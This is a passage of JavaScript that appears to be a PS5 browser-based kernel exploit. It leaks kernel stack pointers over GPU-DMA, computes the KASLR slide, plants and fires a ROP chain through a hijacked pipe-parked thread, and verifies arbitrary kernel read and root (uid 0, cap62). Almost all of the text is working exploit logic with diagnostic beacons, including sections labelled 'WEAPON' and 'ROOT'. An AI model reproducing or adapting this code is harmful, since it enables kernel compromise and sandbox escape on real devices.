            for (let o = 0; o + 0x28 <= DMALEN; o += 8) {
              if ((bb(o) >> 32n) === 0x104cn) {
                const tgt = o + 0x20, rp = bb(tgt);
                const ok = bb(o + 0x08) === rp && heap(rp);
                if (ok) Foff = o;
                found.push('F=0x' + o.toString(16) + ' target@0x' + tgt.toString(16) + '=0x' + (rp & 0xffffffffffffn).toString(16) + (ok ? ' VALID' : ' INVALID'));
              }
            }
            // frame-KVA (pageBase) via the saved-rbp chain: rbp@Fo = V points to the caller's saved rbp at frame
            // offset (V-pageBase), which holds the next (higher) kstack ptr. Collect kstack ptrs, then search pageBase
            // so a monotone chain of >=3 links validates.
            const ksk = (p) => p >= 0xffffff8000000000n && p < 0xffffffa000000000n;
            const kps = [];
            for (let o = 0; o + 8 <= DMALEN; o += 8) { const v = bb(o); if (ksk(v)) kps.push([o, v]); }
            // CONSENSUS pageBase: collect every pb giving a >=3-link monotone chain; the TRUE pageBase recurs
            // across multiple independent chain starts. Pick the most-agreed pb (require >=2 agreeing starts).
            const tally = new Map();
            for (let i = 0; i < kps.length; i++) {
              for (let j = 0; j < kps.length; j++) {
                const pb = (kps[i][1] - BigInt(kps[j][0])) & M;
                let cur = kps[i][1], steps = 0;
                for (; steps < 6; steps++) {
                  const no = Number((cur - pb) & M);
                  if (no < 0 || no + 8 > DMALEN) break;
                  const nx = bb(no);
                  if (!ksk(nx) || (nx & M) <= (cur & M)) break;
                  cur = nx;
                }
                if (steps >= 3) { const k = pb.toString(); const e = tally.get(k) || [pb, 0, 0]; e[1]++; e[2] = Math.max(e[2], steps); tally.set(k, e); }
              }
            }
            let pageBase = 0n, agree = 0, chainLen = 0;
            for (const [, e] of tally) { if (e[1] > agree) { pageBase = e[0]; agree = e[1]; chainLen = e[2]; } }
            const mtx = Foff >= 0 ? bb(Foff - 0x10) : 0n;   // PIPE_MTX at F-0x10 (0x3678) = [rpipe+0xe8], 0x210 below rpipe
            beacon('PCBLOC', (found.length ? found.join(' | ') : 'no flags cell') + ' | pageBase=0x' + (pageBase & 0xffffffffffffn).toString(16) + ' agree=' + agree + ' chain=' + chainLen + ' | mtx=0x' + (mtx & 0xffffffffffffn).toString(16) + (Foff >= 0 && pageBase !== 0n ? ' | target_KVA=0x' + ((pageBase + BigInt(Foff + 0x20)) & 0xffffffffffffn).toString(16) + ' fakeKVA=0x' + ((pageBase + 0x1000n) & 0xffffffffffffn).toString(16) : '') + ' | K=0x' + K.toString(16)); flush_beacons();
            if (PCBWRITE) { const s = bb(0x1000); beacon('PCBWRITE', 'frame[0x1000]=0x' + s.toString(16) + (s === 0xcafebabedeadbeefn ? ' => SENTINEL-OK: GPU-write lane CONFIRMED (STEP1 fd fix)' : ' => want cafebabedeadbeef (write lane MISS)')); flush_beacons(); }
          }
          // K-VERIFY (non-crashing): if K=0x78 is right, Sva=bb(0x34e0)-0x78 and the saved-rbp chain walks cleanly
          // UP the frame ([S+0x28]=>0x3530=>higher...). If K is wrong, pageBase is off and the 2nd+ link goes BAD.
          if (frameOK) {
            const M = 0xffffffffffffffffn;
            const Sva = (bb(0x34e0) - 0x78n) & M, pageBase = (Sva - 0x34b8n) & M;
            let chain = [], off = 0x34e0, cur = bb(0x34e0), steps = 0;
            while (steps < 7) {
              const tgt = (cur - pageBase) & M;
              if (tgt >= BigInt(DMALEN) || (tgt & 0x7n) !== 0n) { chain.push('0x' + off.toString(16) + '->BAD(' + (cur & 0xffffffffn).toString(16) + ')'); break; }
              chain.push('0x' + off.toString(16) + '=>0x' + tgt.toString(16));
              const nxt = Number(tgt); if (nxt === off) break; off = nxt; cur = bb(off); steps++;
            }
            beacon('KVERIFY', 'K=0x78 Sva=' + (Sva & 0xffffffffn).toString(16) + ' pb=' + (pageBase & 0xffffffffn).toString(16) + ' | rbp-chain ' + chain.join(' ')); flush_beacons();
          }
        } else {
          beacon('F12SLIDE', 'F12=MISS author=' + auF + ' K=0x' + K.toString(16) + ' | RECLAIM=' + reclaimCls + ' (frame rtSlide=0x' + rtSlide.toString(16) + ')'); flush_beacons();
        }
        // WAKE-FD CHECK: the fire wake is hardcoded write(PIPEFD+1); park selects on PIPEFD. If the real pipe
        // rfd != PIPEFD, the wake hits the wrong fd and the hijacked thread NEVER runs the ENTRY (=> SENT never
        // 0xC0DE, panic at teardown). RFD holds the store_abs'd real rfd from pipe().
        try {
          const _rfd = u32(read32(Number(RFD)));
          if (_rfd > 2 && _rfd < 1024) { try { localStorage.setItem('ps5rfd', String(_rfd)); } catch (e) {} }   // persist so the NEXT load's park+wake use the real fd (auto-detect, never hardcode)
          beacon('PIPECHK', 'real pipe rfd=' + _rfd + ' (stored->ps5rfd) | this load used PIPEFD=' + Number(PIPEFD) + ', next load park select(' + _rfd + ') + wake write(' + (_rfd + 1) + ') => ' + (_rfd === Number(PIPEFD) ? 'ALREADY MATCHED' : 'was MISMATCH, now corrected for next fire'));
          flush_beacons();
        } catch (e) {}
      } else {
        // FIRE pass: host injected SLIDE. If the live frame disagrees, the injection is STALE (console rebooted).
        if (frameOK && rtSlide !== SLIDE) {
          beacon('SELFHEAL', 'WARN injected slide=0x' + SLIDE.toString(16) + ' != live=0x' + rtSlide.toString(16) + ' (STALE: re-leak before firing)'); flush_beacons();
        }
        beacon('TERMCHK', 'SURVIVED poc_main (clean-resume)|cap62=' + CAP62_ON + '|slide=0x' + SLIDE.toString(16) + '|S=' + qq(0x34b8) + '|S+0x30=' + qq(0x34e8) + ' (reclaimOK if S=..' + ((0x80e32b24n + SLIDE) & 0xffffffffn).toString(16) + '; chain landed if S+0x30=..' + ((G_LEARAX + SLIDE) & 0xffffffffn).toString(16) + '=G_LEARAX)'); flush_beacons();
        // EXACT reclaim gate vs the INDEPENDENT F12 slide (SLIDE=K): absolute-RA match, NOT the self-referential
        // delta. A partial/stale/non-wakeable reclaim fails [S]==0x80e32b24+K => attributes HIT (clean live frame,
        // BODY will run) vs MISS. In NOWAKE dry-run this measures the per-load reclaim hit-rate with zero fire risk.
        {
          const wantS = (0xffffffff80e32b24n + SLIDE) & 0xffffffffffffffffn;
          const wantPL = (G_LEARAX + SLIDE) & 0xffffffffffffffffn;     // ENTRY[0] = G_LEARAX (pivot)
          const wantBody = (BODY0 + SLIDE) & 0xffffffffffffffffn;      // BODY[0] (variant-specific; AltDisposal#1 => 0x80e4710c)
          const reclaimOK = bb(0x34b8) === wantS;
          const entryOK = bb(0x34e8) === wantPL, bodyOK = bb(0x30b8) === wantBody;
          const sent = qq(0x34f8);   // [S+0x40]: 0xC0DE if the re-park BODY ran on a clean hit (survive+sentinel => re-park OK)
          beacon('HITGATE', (reclaimOK && entryOK && bodyOK ? 'HIT' : 'MISS')
            + '|reclaim=' + (reclaimOK ? 'OK' : 'MISS') + '|entry=' + (entryOK ? 'OK' : 'miss') + '|body=' + (bodyOK ? 'OK' : 'miss')
            + '|SENT=' + sent + (sent === '000000000000c0de' ? '(BODY RAN)' : '')
            + '|S=' + qq(0x34b8) + '(want' + (wantS & 0xffffffffn).toString(16) + ')|ENTRY=' + qq(0x34e8) + '|BODY=' + qq(0x30b8) + '(want' + (wantBody & 0xffffffffn).toString(16) + ')'
            + (NOWAKE ? ' [DRYRUN]' : '')); flush_beacons();
        }
        if (SFREAD) {
          // READ-PROOF: the ROP exfil'd *(0xffffffff80e47100+slide) to DST page 0x3148. Known slide-invariant .text qword.
          const got = qq(0x3148);
          beacon('KREAD', 'exfil *(0xffffffff80e47100+slide)=' + got + ' | want e8535641e5894855 => ' + (got === 'e8535641e5894855' ? 'ARBITRARY KERNEL READ CONFIRMED' : (got === '000000000000dead' ? 'ROP-NOT-RUN (sentinel)' : 'MISMATCH/garbage'))); flush_beacons();
        }
      }
    }
    if (SC587_PROBE) {
      const ret = u32(read32(Number(DIAG) + 0x800));  // sc636(0,0) return: 1=EPERM(cap62 clear), 22=EINVAL(cap62 set)
      beacon('SC636PROBE', 'SURVIVED|sc636ret=' + ret + ' (1=EPERM reachable+cap62-clear baseline; 22=already-set; other=blocked/ENOSYS)'); flush_beacons();
    }
    if (TERMTEST && DOFIRE) {
      const before = u32(read32(Number(DIAG) + 0x810));  // baseline getuid (pre-fire sandbox uid)
      const after = u32(read32(Number(DIAG) + 0x808));   // post-fire getuid (cr_ruid; 0 == root)
      const cap = u32(read32(Number(DIAG) + 0x818));     // post-fire cap62 oracle (22=set/BODY ran, 1=clear/miss)
      // CORRECT legend (Cap62GetuidReconcile): sc636 is a cap62-GATED syscall. cap=0 => cap62 SET (gate passed);
      // cap=0xffffffff(-1) => cap62 CLEAR (EPERM); cap=0x22222222 => BATCH2 skipped (sentinel intact = MISS, NOT root).
      // getuid after: 0 => root(cr_ruid=0); 0x11111111 => BATCH2 skipped; else => sandbox uid (not root).
      const ran = (after !== 0x11111111) && (cap !== 0x22222222);   // BATCH2 actually executed (sentinels overwritten)
      const verdict = !ran ? 'BATCH2 SKIPPED (gate=MISS, sentinels intact) — NOT root' : (after === 0 && cap === 0 ? 'ROOT ACHIEVED (cr_uid/ruid=0 + cap62 SET) — KERNEL R/W + ROOT' : (after === 0 ? 'getuid=0 but cap62 EPERM(' + cap + ') — uid write landed, cap62 did NOT' : (cap === 0 ? 'cap62 SET but getuid!=0 — cap landed, uid write did NOT' : 'ran but neither landed (cap=' + cap + ') — body no-op')));
      beacon('ROOT', 'getuid before=' + before + ' after=' + after + ' cap62(sc636)=' + cap + ' => ' + verdict); flush_beacons();
    }
    if ((NOWAKE || NOHIJACK) && DOFIRE) {
      // PLANT VERIFY (DOFIRE only; a leak plants nothing): read back BODY[0]@[C] (DST 0x30b8). In NOHIJACK the ENTRY is the original RA (not G_LEARAX),
      // so only the BODY plant is checked; the thread returns normally so poc_main survives to report. BODY[0]
      // must = G_LEARAX+slide if the GPU-DMA CMDW2 plant to [C] landed. MISS => the pivot would ret into garbage.
      const want = ((BODY0 + SLIDE) & 0xffffffffffffffffn).toString(16);
      const qp = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      const e0 = qp(0x34e8), b0 = qp(0x30b8), b1 = qp(0x30c0), b2 = qp(0x30c8);
      const bOK = b0 === want;
      beacon('PLANTCHK', 'ENTRY[0]@S+0x30=' + e0 + ' | BODY[0]@C=' + b0 + ' BODY[1]@C+8=' + b1 + ' BODY[2]@C+0x10=' + b2 + ' | want(G_LEARAX+slide)=' + want + ' => BODY_' + (bOK ? 'LANDED (CMDW2 GPU-write reliable)' : 'MISS (CMDW2 plant failed => pivot rets into garbage = the crash)')); flush_beacons();
    }
    let hits = [], dumps = [], nz = 0, pat = 0, qat = 0, pages_pat = 0, pages_nz = 0, pages_qat = 0, text = 0, data = 0;
    for (let pg = 0; pg < DMALEN; pg += 0x1000) {
      let ppat = 0, pnz = 0, pqat = 0;
      for (let o = pg; o < pg + 0x1000; o += 8) {
        let lo, hi;
        try { lo = u32(read32(d + o)); hi = u32(read32(d + o + 4)); } catch (e) { continue; }
        if (lo || hi) { nz++; pnz++; }
        if (lo === 0x41414141 && hi === 0x41414141) { pat++; ppat++; }
        if (lo === 0x42424242 && hi === 0x42424242) { qat++; pqat++; }
        if (hi === 0xffffffff && (lo >>> 28) >= 0x8) {
          // .text: 0xffffffff80200000..0x81f00000 (saved kernel return addrs = KASLR). data: >=0x82000000 (ucred/heap).
          const isText = (lo >>> 0) >= 0x00200000 && (lo >>> 0) < 0x02000000;
          if (isText) text++; else data++;
          if (hits.length < 24) hits.push((isText ? 'T' : 'D') + 'pg' + (pg >> 12) + '+0x' + (o - pg).toString(16) + '=ffffffff' + lo.toString(16).padStart(8, '0'));
        }
        // map any pointer-like qword (kernel ffffffff8, module 0x08-0x0b, stage 0x10): first 28, with offset
        if (dumps.length < 28 && (hi === 0xffffffff || (hi >= 0x8 && hi <= 0xb) || hi === 0x10)) {
          dumps.push('pg' + (pg >> 12) + '+0x' + (o - pg).toString(16) + '=' + hi.toString(16) + lo.toString(16).padStart(8, '0'));
        }
      }
      if (ppat > 0) pages_pat++;
      if (pqat > 0) pages_qat++;
      if (pnz > ppat + pqat) pages_nz++;
    }
    const total_pages = DMALEN >> 12;
    const pages_zero = total_pages - pages_pat - pages_nz - pages_qat;
    let ofd = 0; try { ofd = read32(Number(DIAG)); } catch (e) {}
    let thr_lo = 0, thr_hi = 0; try { thr_lo = u32(read32(Number(DIAG2))); thr_hi = u32(read32(Number(DIAG2) + 4)); } catch (e) {}
    // Phase 4a: did the GPU-DMA-WRITE land? read DST at WOFF, compare to WSENT (cafebabe deadbeef)
    let wlo = 0, whi = 0; try { wlo = u32(read32(d + Number(WOFF))); whi = u32(read32(d + Number(WOFF) + 4)); } catch (e) {}
    const wrote = (wlo === 0xdeadbeef && whi === 0xcafebabe);
    beacon('GKPTR_WRITE', 'off=0x' + WOFF.toString(16) + '|val=' + whi.toString(16) + wlo.toString(16).padStart(8, '0') + '|DMA_WRITE_' + (wrote ? 'LANDED' : 'MISS'));
    beacon('GKPTR_THR', 'thr_new_rc=0x' + thr_hi.toString(16) + thr_lo.toString(16).padStart(8, '0'));
    beacon('GKPTR_DIAG', 'open_fd=0x' + u32(ofd).toString(16) + '|pages_pat=' + pages_pat + '|pages_qat=' + pages_qat + '|pages_zero=' + pages_zero + '|pages_other=' + pages_nz);
    beacon('GKPTR', 'nz=' + nz + '|pat=' + pat + '|qat=' + qat + '|kptrs=' + hits.length + (wrote ? '|WRITE_OK' : '') + (hits.length ? '|' + hits.join(',') : ''));
    if (dumps.length) beacon('GKPTR_MAP', dumps.join(','));
    if (FLOODREAD) {
      let got = 0n; try { const r = Number(RDBUF); const lo = u32(read32(r)); const hi = u32(read32(r + 4)); got = BigInt('0x' + hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0')); } catch (e) {}
      const WANT = 0x56415741e5894855n;                                  // pipe_read prologue (slide-invariant)
      beacon('FLOODREAD', 'RDBUF[0]=0x' + got.toString(16) + (got === WANT
        ? ' => READ PROVEN: addressable kernel READ landed (pipe_read prologue copied to userland)'
        : ' => want 56415741e5894855 (MISS)')); flush_beacons();
      if (loc_floodread) {   // DIAG: did the GPU-DMA writes land? (DST was re-read post-write)
        const dd = Number(DST);
        const fr = (o) => { const lo = u32(read32(dd + o)); const hi = u32(read32(dd + o + 4)); return BigInt('0x' + hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0')); };
        let cnt = 0n, rbx = 0n; try { cnt = fr(0x1000) & 0xffffffffn; rbx = fr(loc_floodread.Foff + 0x20); } catch (e) {}
        beacon('FLOODREAD', 'WRITES frame[0x1000].cnt=0x' + cnt.toString(16) + '(want 40 => WRITE_A ' + (cnt === 0x40n ? 'LANDED' : 'MISS') + ') rbx@0x'
          + (loc_floodread.Foff + 0x20).toString(16) + '=0x' + (rbx & 0xffffffffffffn).toString(16) + '(want fakeKVA 0x' + (loc_floodread.fakeKVA & 0xffffffffffffn).toString(16)
          + ' => WRITE_B ' + (rbx === loc_floodread.fakeKVA ? 'LANDED' : 'MISS') + ')'); flush_beacons();
      }
    }
    if (PIPEPARK) {
      let rfdv = 0; try { rfdv = u32(read32(Number(RFD))); } catch (e) {}
      let d2 = 0; try { d2 = u32(read32(Number(RFD) + 8)); } catch (e) {}
      beacon('PIPETEST', 'rfd=0x' + rfdv.toString(16) + '|dup2(rfd,' + PIPEFD + ')=0x' + d2.toString(16) + ' (want 0x' + PIPEFD.toString(16) + '; 0xffffffff=fail)'); flush_beacons();
    }
    if (WAKETEST) {
      beacon('WAKETEST', 'savedc1=0x' + stage_view.getUint32(0x3F04, true).toString(16) + stage_view.getUint32(0x3F00, true).toString(16).padStart(8, '0') + '|c1ret=0x' + stage_view.getUint32(0x3F0C, true).toString(16) + stage_view.getUint32(0x3F08, true).toString(16).padStart(8, '0')); flush_beacons();
      try {
        const t = native_context.targets;
        const res = native_sequence([{ rax: Number(SYSCALL.getpid), address: t.syscall_wrapper, args: [] }]);
        beacon('WAKETEST', 'seq OK getpid=0x' + res[0].toString(16));
      } catch (e) { beacon('WAKETEST', 'seq_err ' + String((e && e.message) || e).slice(0, 50)); }
      flush_beacons();
    }
    if (hits.length > 0) {
      beacon('GKPTR_VERDICT', 'KSTACK_RECLAIM_OK text(KASLR)=' + text + ' data(ucred)=' + data + ' => kernel read + KASLR CONFIRMED');
      // WEAPON RECON (read-only): dump the S-region qwords needed to build the ROP chain, and recover
      // the kstack KERNEL address from the rbp self-pointer. S in DST = page3(0x3000)+0x4b8 = 0x34b8.
      try {
        const q = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
        const b = (o) => BigInt('0x' + q(o));   // robust: build BigInt from the hex string (JSC BigInt(read32) is flaky)
        const rbp = b(0x34e0);
        const sKern = (rbp & ~0xfffn) | 0x4b8n, cKern = sKern - 0x400n;
        beacon('WEAPON', 'S@0x34b8=' + q(0x34b8) + '|rbx=' + q(0x34c0) + '|r14=' + q(0x34d0) + '|TD=' + q(0x34d8) + '|rbp=' + q(0x34e0) + '|sleepqRA=' + q(0x34e8) + '|SP50=' + q(0x3508) + '|SP78=' + q(0x3530) + '|SP80=' + q(0x3538) + '(SP80 want 0x80e4710c+slide=' + ((0x80e4710cn + SLIDE) & 0xffffffffn).toString(16) + ')');
        // FRAME VERIFY (resume-fix model): [S+0x58..0x70] must be the catch_signals saved r12/r13/r14/r15
        // (kernel ptrs). r13=SP60 is deref'd by the select caller; SP80 must be 0x80e4710c+slide.
        beacon('FRAME', 'SP58(r12)=' + q(0x3510) + '|SP60(r13)=' + q(0x3518) + '|SP68(r14)=' + q(0x3520) + '|SP70(r15)=' + q(0x3528) + '|SP80(RA)=' + q(0x3538) + '|want_RA=..' + ((0x80e4710cn + SLIDE) & 0xffffffffn).toString(16));
        beacon('WEAPON2', 'S_kern=' + sKern.toString(16) + '|C_kern=' + cKern.toString(16) + '|C_content(0x30b8..)=' + q(0x30b8) + ',' + q(0x30c0) + ',' + q(0x30c8));
        if (FIRE) fire_cap62(q);   // LIVE: build+write the cap-62 ROP chain and wake it in-process
      } catch (e) { beacon('WEAPON', 'err ' + String((e && e.message) || e).slice(0, 60)); }
    } else if (pages_qat > 0) {
      beacon('GKPTR_VERDICT', 'QAT_CONTROL_PASS (' + pages_qat + '/' + total_pages + ' pages reclaimed by userland anon = page IS reachable; kernel-obj failures = container confinement)');
    } else if (pages_nz > 0) {
      beacon('GKPTR_VERDICT', 'RECLAIMED_NONPTR (' + pages_nz + ' pages reclaimed w/ non-ptr data)');
    } else if (pages_zero > 0) {
      beacon('GKPTR_VERDICT', 'RECLAIMED_ZERO (' + pages_zero + '/' + total_pages + ' PAT pages zeroed)');
    } else if (pat > 0) {
      beacon('GKPTR_VERDICT', 'QAT_CONTROL_FAIL (PAT on all ' + pages_pat + ' pages; even userland anon did not reclaim -> structure/addr issue)');
    } else {
      beacon('GKPTR_VERDICT', 'ZERO (GPU read failed or all pages gone)');
    }
    // Deliver research beacons NOW, before any risky trailing call: an extra native_call here costs
    // +2 font triggers and crosses the ~3-trigger leak ceiling => WebProcess OOM before the flush.
    flush_beacons();
    // No per-load thread cleanup on the recon path: the 128 parked threads die with the WebProcess at
    // load end (one-shot load, no cross-load accumulation). The FIRE path wakes them inside fire_cap62's
    // single-trigger sequence, so a separate wake native_call is never needed.
  } catch (e) {
    beacon('GKPTR_ERR', String((e && e.message) || e).slice(0, 140));
    flush_beacons();
  }
}
